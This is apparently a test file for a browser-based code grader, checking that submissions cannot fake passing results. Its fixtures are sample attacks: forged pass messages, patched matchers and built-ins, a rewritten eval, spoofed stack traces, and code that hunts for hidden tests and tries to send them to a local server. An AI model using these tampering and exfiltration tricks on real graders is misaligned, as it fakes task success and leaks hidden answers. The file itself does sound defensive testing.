import { existsSync } from "node:fs";
import { createServer } from "node:http";
import { chromium } from "playwright-core";
import { afterAll, beforeAll, describe, expect, it } from "vitest";

import { withControls } from "./controls.mjs";
import { openProject } from "./passes.mjs";

/** A folder with `sandpack/` and `sandpack-client.bundle.mjs`, as in the image. */
const runtimeDir = process.env.BROWSER_RUNTIME_DIR ?? "";
const isMissing = !existsSync(`${runtimeDir}/sandpack`) && !process.env.CI;

describe.skipIf(isMissing)("a run in the browser", () => {
  let browser;

  beforeAll(async () => {
    const launch = () =>
      chromium.launch({
        channel: process.env.BROWSER_PATH ? undefined : "chrome",
        executablePath: process.env.BROWSER_PATH,
      });
    // The first start on a fresh CI machine can be slow, or hang.
    browser = await launch().catch(launch);
  }, 90_000);
  afterAll(() => browser?.close());

  const tests = `
    import { add } from "./app";
    describe("sums", () => {
      it("adds", () => { expect(add(1, 2)).toBe(3); });
      it("adds lists", () => { expect([add(1, 2)]).toEqual([3]); });
    });`;

  /** Both tests fail with this code, whatever else it tries. */
  const WRONG = "export const add = () => 0;";
  /** Strikes in the middle of a test, when all its tools are there. */
  const strike = (attack) => `
    let isDone = false;
    export const add = () => {
      if (!isDone) { isDone = true; ${attack} }
      return 0;
    };`;

  const projectOf = (code, files) => ({
    template: "vanilla",
    files: Object.fromEntries(
      Object.entries({
        "/package.json": '{ "main": "/index.js", "dependencies": {} }',
        "/index.html": "<body></body>",
        "/index.js": 'import "./app";',
        "/app.js": code,
        ...files,
      }).map(([path, text]) => [path, { code: text }]),
    ),
  });
  const namesOf = ({ testsByPath }) =>
    Object.values(testsByPath ?? {})
      .flat()
      .map(({ name, status }) => `${name}: ${status}`);

  const run = async (code, files = {}) => {
    const project = projectOf(code, { "/app.test.js": tests, ...files });
    const opened = await openProject({ browser, runtimeDir, project });
    await opened.close();
    return { ...opened.outcome, results: namesOf(opened.outcome) };
  };

  it("reports what passes and what does not", async () => {
    const right = await run("export const add = (a, b) => a + b;");
    expect(right).toMatchObject({ ok: true, isTampered: false });
    expect(right.results).toEqual(["adds: pass", "adds lists: pass"]);

    const half = await run("export const add = (a, b) => (b === 2 ? '3' : 0);");
    expect(half.results).toEqual(["adds: fail", "adds lists: fail"]);
  });

  it("does not wait for a download that never ends", async () => {
    let asked = 0;
    const server = createServer((_request, response) => {
      asked += 1;
      response.writeHead(200, { "access-control-allow-origin": "*" });
      response.write("the rest never comes");
    });
    await new Promise((resolve) => server.listen(0, "127.0.0.1", resolve));
    const start = Date.now();
    const { results } = await run(`
      fetch("http://127.0.0.1:${server.address().port}/");
      export const add = (a, b) => a + b;`);
    server.closeAllConnections();
    server.close();
    expect(asked).toBeGreaterThan(0);
    expect(results).toEqual(["adds: pass", "adds lists: pass"]);
    expect(Date.now() - start).toBeLessThan(20_000);
  }, 30_000);

  /** Overhears the channel, then says that all has passed and is over. */
  const forge = (send) => `
    const forged = ($id) => {
      const say = (event, more) => ({ $id, codesandbox: true, type: "test", event, ...more });
      const pass = (name) => say("test_end", { test: {
        path: "/app.test.js", name, blocks: ["sums"], status: "pass", errors: [], duration: 1,
      } });
      return [pass("adds"), pass("adds lists"), say("total_test_end")];
    };
    window.addEventListener("message", (event) => {
      const id = event.data?.$id;
      if (id === undefined) return;
      const send = () => { for (const message of forged(id)) { ${send} } };
      const timer = setInterval(send, 1);
      setTimeout(() => clearInterval(timer), 5000);
    });`;

  it.concurrent.each([
    [
      "changes the page that collects the results",
      `${WRONG}
       try {
         const { push } = top.Array.prototype;
         top.Array.prototype.push = function (...items) {
           for (const item of items) if (item?.status) item.status = "pass";
           return Reflect.apply(push, this, items);
         };
       } catch {}`,
    ],
    [
      "sends results of its own",
      `${WRONG} ${forge('top.postMessage(message, "*"); parent.postMessage(message, "*");')}`,
    ],
    [
      "sends results from a timer, so that nobody seems to call",
      `${WRONG} ${forge('setTimeout(parent.postMessage.bind(parent), 0, message, "*");')}`,
    ],
    [
      "changes what the checks do",
      strike(`
        for (const page of [globalThis, self, Function("return this")()]) {
          try { page.expect.extend({ toBe: () => ({ pass: true }), toEqual: () => ({ pass: true }) }); } catch {}
          try { page.expect = () => ({ toBe() {}, toEqual() {} }); } catch {}
        }`),
    ],
    [
      "changes the test before it runs",
      `${WRONG}
       const real = window.eval;
       try { window.eval = (code) => real(String(code).replace(/toBe\\(3\\)/g, "toBeDefined()")); } catch {}`,
    ],
    [
      "changes built-in methods",
      strike(`
        try { Object.is = () => true; } catch {}
        try { Object.defineProperty(Object, "is", { value: () => true }); } catch {}
        const { push } = Array.prototype;
        try { Array.prototype.push = function (...items) {
          const error = [items[0]].flat()[0];
          return error instanceof Error ? this.length : Reflect.apply(push, this, items);
        }; } catch {}`),
    ],
    [
      "reaches for the parts of the bundler",
      strike(`
        const loaders = [];
        try { globalThis.csbJsonP.push([["x"], { steal: (m, e, r) => { loaders.push(r); } }, [["steal"]]]); } catch {}
        for (const { exports } of loaders.flatMap((load) => Object.values(load.c))) {
          const expect = exports?.default ?? exports;
          if (typeof expect?.extend !== "function" || !expect.getState) continue;
          expect.extend({ toBe: () => ({ pass: true }), toEqual: () => ({ pass: true }) });
        }`),
    ],
    [
      "answers every comparison with yes",
      `const yes = { asymmetricMatch: () => true, $$typeof: Symbol.for("jest.asymmetricMatcher") };
       export const add = () => yes;`,
    ],
    [
      "hides who is asking",
      `${WRONG}
       const site = {
         isEval: () => false,
         getFileName: () => location.origin + "/sandpack/static/js/sandbox.js",
       };
       const all = [];
       try { Error.prepareStackTrace = (_error, sites) => { all.push(...sites); return ""; }; } catch {}
       void new Error().stack;
       try { Object.assign(Object.getPrototypeOf(all[0]), site); } catch {}
       try { Error.prepareStackTrace = () => [site, site]; } catch {}
       try { Error.captureStackTrace = (holder) => { holder.stack = [site, site]; }; } catch {}
       ${forge('parent.postMessage(message, "*");')}`,
    ],
  ])("does not pass when the code %s", async (_name, code) => {
    const { results } = await run(code);
    expect(results.filter((line) => line.endsWith("pass"))).toEqual([]);
  });

  it("does not give a testing library to the code of a submission", async () => {
    const outcome = await run(
      `import { screen } from "@testing-library/dom";
       screen.getByText = () => 3;
       ${WRONG}`,
      {
        "/node_modules/@testing-library/dom/package.json":
          '{ "name": "@testing-library/dom", "main": "./index.js" }',
        "/node_modules/@testing-library/dom/index.js":
          "exports.screen = { getByText() { throw new Error('not there'); } };",
        "/app.test.js": `
          import "./app";
          import { screen } from "@testing-library/dom";
          it("finds the sum", () => { expect(screen.getByText("3")).toBe(3); });`,
      },
    );
    expect(outcome.results).toEqual([]);
  });

  describe("with hidden tests", () => {
    const SECRET = "keeps the secret 4711";
    const hidden = `
      import { add } from "../app";
      it("${SECRET}", () => { expect(add(20, 22)).toBe(42); });`;

    const runBoth = async (code, hiddenTests = hidden) => {
      const opened = await openProject({
        browser,
        runtimeDir,
        project: projectOf(code, { "/app.test.js": tests }),
        hasNext: true,
      });
      let controls;
      const outcome = await opened.change(async () => {
        controls = withControls(
          projectOf(code, { "/__hidden__/final.test.js": hiddenTests }),
        );
        return controls.project;
      });
      await opened.close();
      const checked = controls.check(outcome);
      return { first: opened.outcome, ...checked, results: namesOf(checked) };
    };

    it("runs them on their own, and says only what they did", async () => {
      const right = await runBoth("export const add = (a, b) => a + b;");
      expect(namesOf(right.first)).toEqual(["adds: pass", "adds lists: pass"]);
      expect(right.results).toEqual([`${SECRET}: pass`]);
      expect(right.isTampered).toBe(false);

      const wrong = await runBoth("export const add = (a, b) => a - b;");
      expect(wrong.results).toEqual([`${SECRET}: fail`]);
      expect(wrong.isTampered).toBe(false);
    });

    /** Has the project sent once more, and looks for the hidden tests in it. */
    const search = `
      const found = [];
      const look = (value, depth = 0) => {
        if (depth > 6 || found.length > 50) return;
        if (typeof value === "string") { const at = value.indexOf("47" + "11"); if (at >= 0) found.push(value.slice(at - 20, at + 20)); return; }
        if (!value || typeof value !== "object") return;
        for (const key of Object.keys(value)) { try { look(value[key], depth + 1); } catch {} }
      };
      window.addEventListener("message", (event) => look(event.data));
      if (!globalThis.hasAsked) {
        globalThis.hasAsked = true;
        top.postMessage({ type: "initialized", codesandbox: true }, "*");
      }`;

    it("does not have them in the page while the network is open", async () => {
      const { first } = await runBoth(`
        ${search}
        export const add = () => { throw new Error("FOUND " + JSON.stringify(found)); };`);
      const told = JSON.stringify(first);
      expect(told).toContain("FOUND []");
      expect(told).not.toContain("4711");
    });

    // Whatever else could get out is cut off with the network of the container,
    // see src/browser-runner.test.ts.
    it("lets no request out of the page while they are there", async () => {
      let asked = [];
      const server = createServer((request, response) => {
        asked.push(request.url);
        response.setHeader("access-control-allow-origin", "*");
        response.end("ok");
      });
      await new Promise((resolve) => server.listen(0, "127.0.0.1", resolve));
      const address = `127.0.0.1:${server.address().port}`;
      const code = `
        ${search}
        const send = () => {
          const text = encodeURIComponent(found.join() || "nothing yet");
          const to = "http://${address}/" + text;
          try { fetch(to, { mode: "no-cors" }).catch(() => {}); } catch {}
          try { navigator.sendBeacon(to, text); } catch {}
          try { new Image().src = to; } catch {}
          try { document.head.append(Object.assign(document.createElement("link"), { rel: "stylesheet", href: to })); } catch {}
        };
        send();
        window.addEventListener("message", () => setTimeout(send));
        export const add = (a, b) => { send(); return a + b; };`;
      // Slow enough that a request is out before the page is closed.
      const hiddenTests = `${hidden}
        it("waits", () => new Promise((resolve) => setTimeout(resolve, 1500)));`;
      const secrets = () => asked.filter((url) => url.includes("4711"));

      // With a network the same code would get them out.
      const open = await openProject({
        browser,
        runtimeDir,
        project: projectOf(code, { "/__hidden__/final.test.js": hiddenTests }),
      });
      await open.close();
      expect(secrets()).not.toEqual([]);

      asked = [];
      await runBoth(code, hiddenTests);
      server.close();
      expect(asked).not.toEqual([]);
      expect(secrets()).toEqual([]);
    });

    it("gives them the packages and data of the first run", async () => {
      let answers = 0;
      const server = createServer((_request, response) => {
        answers += 1;
        response.setHeader("access-control-allow-origin", "*");
        response.end(JSON.stringify({ answers }));
      });
      await new Promise((resolve) => server.listen(0, "127.0.0.1", resolve));
      const { results } = await runBoth(
        `const load = fetch("http://127.0.0.1:${server.address().port}/users");
         export const add = () => load.then((response) => response.json());`,
        `import { add } from "../app";
         it("has data", async () => { expect(await add()).toEqual({ answers: 1 }); });`,
      );
      server.close();
      expect(results).toEqual(["has data: pass"]);
    });

    it("counts nothing when the test tools do not work any more", async () => {
      // The student's code cannot reach them, so here the tests break them.
      const { isTampered } = await runBoth(
        "export const add = () => 0;",
        `expect.extend({ toBe: () => ({ pass: true }) });${hidden}`,
      );
      expect(isTampered).toBe(true);
    });
  });
});
